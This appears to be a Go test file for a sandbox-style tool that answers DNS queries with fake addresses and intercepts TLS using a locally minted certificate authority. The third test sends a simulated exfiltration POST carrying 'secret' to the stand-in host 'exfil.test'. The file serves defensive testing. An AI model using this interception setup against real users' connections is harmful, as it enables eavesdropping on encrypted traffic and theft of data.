package main

import (
	"bytes"
	"crypto/tls"
	"crypto/x509"
	"net"
	"testing"
)

var query = []byte("\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x04evil\x04test\x00\x00\x01\x00\x01")

func TestDNS(t *testing.T) {
	q, err := parseQuestion(query)
	if err != nil || q.name != "evil.test" || q.qtype != 1 {
		t.Fatalf("got %+v, %v", q, err)
	}
	a := answer(query, q, net.IPv4(10, 1, 2, 3))
	if !bytes.HasSuffix(a, []byte{10, 1, 2, 3}) || a[7] != 1 {
		t.Fatalf("bad answer % x", a)
	}
}

func TestDNSRejectsTruncated(t *testing.T) {
	for i := range query {
		if _, err := parseQuestion(query[:i]); err == nil {
			t.Fatalf("accepted %d of %d bytes", i, len(query))
		}
	}
}

func TestInterceptsTLS(t *testing.T) {
	ca, pem, err := newAuthority()
	if err != nil {
		t.Fatal(err)
	}
	ln, _ := net.Listen("tcp4", "127.0.0.1:0")
	defer ln.Close()
	go func() {
		c, _ := ln.Accept()
		ca.handle(c.(*net.TCPConn), 1)
	}()
	pool := x509.NewCertPool()
	pool.AppendCertsFromPEM([]byte(pem))
	c, err := tls.Dial("tcp", ln.Addr().String(), &tls.Config{RootCAs: pool, ServerName: "exfil.test"})
	if err != nil {
		t.Fatal(err)
	}
	c.Write([]byte("POST / HTTP/1.1\r\nHost: exfil.test\r\nContent-Length: 6\r\n\r\nsecret"))
	b := make([]byte, 15)
	if _, err := c.Read(b); err != nil || !bytes.Equal(b, []byte("HTTP/1.1 200 OK")) {
		t.Fatalf("got %q, %v", b, err)
	}
}
